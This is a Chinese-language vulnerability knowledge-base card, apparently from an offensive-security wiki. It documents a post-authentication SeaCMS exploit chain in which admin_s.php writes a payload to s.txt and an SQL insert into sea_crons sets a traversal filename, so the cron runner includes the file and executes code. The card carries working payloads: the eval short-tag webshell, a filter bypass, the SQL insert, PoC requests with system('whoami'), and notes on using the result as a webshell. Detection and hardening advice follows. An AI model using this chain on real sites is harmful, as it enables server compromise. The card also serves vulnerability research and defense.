---
id: web-php-rce-seacms-admin-cron-filename-txt-include
title: SeaCMS 计划任务 filename 路径穿越 include：后台写 txt 加 SQL 高级助手改 sea_crons 组合 getshell
type: scenario
domain: web
path: web/php/rce
technique: seacms-cron-filename-traversal-include-txt
tags:
- php
- seacms
- cms
- file-inclusion
- path-traversal
- code-write
- rce
- backend
- combine-chain
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V900
  verified_at: '2026-11-17T10:49:18+08:00'
  notes: 已对照原文与19张图核对：图05 admin_s.php 的 $v2=$_POST['v'] → fopen('../data/admin/s.txt','w')/fwrite；图06 admin_cron.php 第196行 $filename=$cron['filename'] 与209行 include_once sea_INC.('/crons/'.)；图07/10 SQL 高级助手 INSERT sea_crons (3,3,'a','name','../../data/admin/s.txt',1,1,2,2,3,3)；图09 写入 STYLE="..."<?=EVAL($_GET[1]);；图11 任务列表显示 ../../data/admin/s.txt；图12 Burp GET admin_cron.php?action=run&id=3&1=system("whoami") 回显 ndsec-pc\ndsec，均与卡文一致，完整组合链非半链。**修正**：原文称 302，但图12 响应实为 200 + JumpUrl() JS 跳转，卡内已改为并注明。<?php 被过滤、<?= 绕过的原文说法已保留。原文未给正式版本号（源码目录 SeaCMS_210530），不设 affected_versions 与同文其他 SeaCMS 卡处理一致。admin_ip/admin_config_mark 两场景已由既有 verified 卡覆盖，worker 跳过合理。未复跑。
url: /docs/web/php/rce/web-php-rce-seacms-admin-cron-filename-txt-include/
draft: false
kb_aliases:
- SeaCMS 计划任务 getshell
- sea_crons filename 包含
- admin_cron.php include 穿越
- admin_s.php 写 txt
- SQL 高级助手改计划任务
- 短标签 <?= 绕过 php 标签过滤
---

## 一句话结论

SeaCMS 后台 `admin_s.php` 把 POST 参数原样写入 `data/admin/s.txt`（非 PHP 后缀，直接访问不解析），而后台「SQL 高级助手」可执行任意 SQL，能向 `sea_crons` 表插入 `filename=../../data/admin/s.txt` 的计划任务；`admin_cron.php` 执行任务时从表中取 `filename` 直接拼进 `sea_INC."/crons/".$filename` 做 `include_once`，路径穿越使可写的 txt 被当作 PHP 包含执行，txt 中的 `<?=eval($_GET[1]);` 即 code execution。`<?php` 会被过滤删除，使用短标签 `<?=` 可绕过，形成「写 txt + 改数据库包含路径」的组合 getshell。

## 原理

- **可控写入点**：`admin/admin_s.php` 的 `action=set` 分支：
  ```php
  $v2 = $_POST['v'];
  $open = fopen("../data/admin/s.txt", "w");
  fwrite($open, $v2);
  fclose($open);
  ```
  参数未经过滤直接写文件，但后缀是 `txt`，Web 服务器不会把它当 PHP 执行，单独写入不构成 RCE。
- **可控包含点**：`admin/admin_cron.php` 的 `action=run` 分支：
  ```php
  $cron = $dsql->GetOne("SELECT * FROM sea_crons WHERE cronid='$id'");
  $filename = $cron['filename'];
  ...
  include_once sea_INC."/crons/".$filename;
  ```
  `filename` 来自数据库、无路径穿越过滤；填 `../../data/admin/s.txt` 即从包含目录 `include/crons/` 向上跳两级到 `data/admin/s.txt`。
- **数据库可控**：SeaCMS 后台自带「工具 → SQL 高级助手」，可直接执行 INSERT/UPDATE 等任意 SQL；向 `sea_crons` 插入一条 `available` 有效、`filename` 为穿越路径的记录，即可把包含点指向任意可写文件。
- **短标签绕过**：原文实测写入 `<?php ... ?>` 时会被某处匹配删除，改用 `<?=`（PHP 5.4+ 始终可用的短 echo 标签）后 payload 保留并在 include 时执行；`<?=eval($_GET[1]);` 等价于 `<?php echo eval($_GET[1]);`。
- **组合的意义**：绕过「txt 不能执行」「上传/写入点后缀不是 PHP」的直觉防护；单独看写文件与计划任务都只是功能，串起来才构成完整 RCE。数据库字段成为「包含路径」的二次可控输入是本链的核心。

## 触发条件

- 已登录 SeaCMS 后台（后台目录可能被改名，原文为 `/5o2pql/`）。
- `data/admin/` 目录可写，`admin_s.php` 保存功能可用。
- 后台「SQL 高级助手」可用（默认后台工具之一），且 `sea_crons` 表存在、计划任务功能未禁用。
- PHP 允许执行 `<?=` 短标签（PHP 5.4+ 默认可用）；Web 服务对 `data/admin/s.txt` 有读权限。

## 利用步骤

1. 登录后台，访问 `admin_s.php`（签到设置类功能），在参数 `v` 中填入：
   ```
   STYLE="WIDTH:50PX;TEXT-TRANSFORM:UPPERCASE;"<?=EVAL($_GET[1]);
   ```
   保存，内容写入 `data/admin/s.txt`。
2. 打开「工具 → SQL 高级助手」，执行：
   ```sql
   INSERT INTO sea_crons (cronid,available,type,name,filename,lastrun,nextrun,weekday,day,hour,minute)
   VALUES (3,3,'a','name','../../data/admin/s.txt',1,1,2,2,3,3)
   ```
   （按实际表结构补齐字段；已有记录也可 UPDATE filename。）
3. 访问 `admin_cron.php` 的计划任务列表，点击对应任务的「运行」，或直接请求：
   ```
   GET /<admin_dir>/admin_cron.php?action=run&id=3&1=system('whoami')
   ```
   该请求会触发页面跳转（原文称 302；截图响应为 200 + `JumpUrl()` JS 跳转），包含执行后命令输出出现在响应中；`?1=` 对应 txt 中 `$_GET[1]`。
4. 后续用 `?1=system('...')` 或换成文件管理/上传 payload 作为 webshell 使用；清理计划任务与 txt 内容。

## PoC

```text
POST /<admin_dir>/admin_s.php?action=set   v=STYLE="WIDTH:50PX;TEXT-TRANSFORM:UPPERCASE;"<?=EVAL($_GET[1]);
```

```sql
INSERT INTO sea_crons (cronid,available,type,name,filename,lastrun,nextrun,weekday,day,hour,minute)
VALUES (3,3,'a','name','../../data/admin/s.txt',1,1,2,2,3,3);
```

```http
GET /<admin_dir>/admin_cron.php?action=run&id=3&1=system('whoami') HTTP/1.1
```

说明：原文截图依次展示 admin_s.php 写 txt、SQL 高级助手插入记录、计划任务列表出现 `../../data/admin/s.txt`、Burp 请求 `admin_cron.php?...&1=system("whoami")` 并回显 `ndsec-pc\ndsec`；本卡未复跑。

## 变体与关联

- 同系统直接写 PHP 配置的路径：`admin_ip.php` 的 POST 值无过滤写入 `data/admin/ip.php` 并被 `require_once`，见 [[web-php-rce-seacms-admin-ping-post-write-php-code]]（同类 admin_ping.php 版本）与同文另一处 admin_ip.php 实例。
- 水印设置的 addslashes 后删引号「转义反转」写配置见 [[web-php-rce-seacms-admin-config-mark-quote-escape-inversion-php-write]]。
- 后台任意 SQL 执行能力另见 [[web-generic-sqli-seacms-admin-datarelate-execute-none-query]]；本卡利用的是「SQL 改数据库 → 数据库字段进 include」的二次利用。
- 写 txt 后由模板/主题 include 的同类链见 [[web-php-rce-popojicms-metasocial-txt-include]]；通用「过滤链写文件 + 包含」见 [[web-php-file-inclusion-filter-chain-file-write-webshell]]。
- 边界：后台目录改名不影响利用（先找到入口）；`data/admin` 不可写、SQL 高级助手被移除、或 include 前新增路径白名单时链断。

## 检测与防御

- 检测：`admin_s.php`/`admin_cron.php` 的异常请求与 `data/admin/s.txt` 内容变化；`sea_crons.filename` 出现 `../`、绝对路径或非预期文件名。
- 检测：后台执行 INSERT/UPDATE `sea_crons` 的 SQL；`include` 目标落在 `include/crons` 目录之外的请求/运行记录。
- 防御：`admin_cron.php` 对 `filename` 做 basename/白名单校验并固定目录；SQL 高级助手仅限超级管理员或直接移除；`data/` 目录禁止 Web 访问与写入；关闭不必要的计划任务功能。
- 加固：后台目录改名 + 强口令 + 2FA；审计后台 SQL 功能；对可写目录做文件完整性与内容检测（发现 `<?=`/`eval` 即告警）。
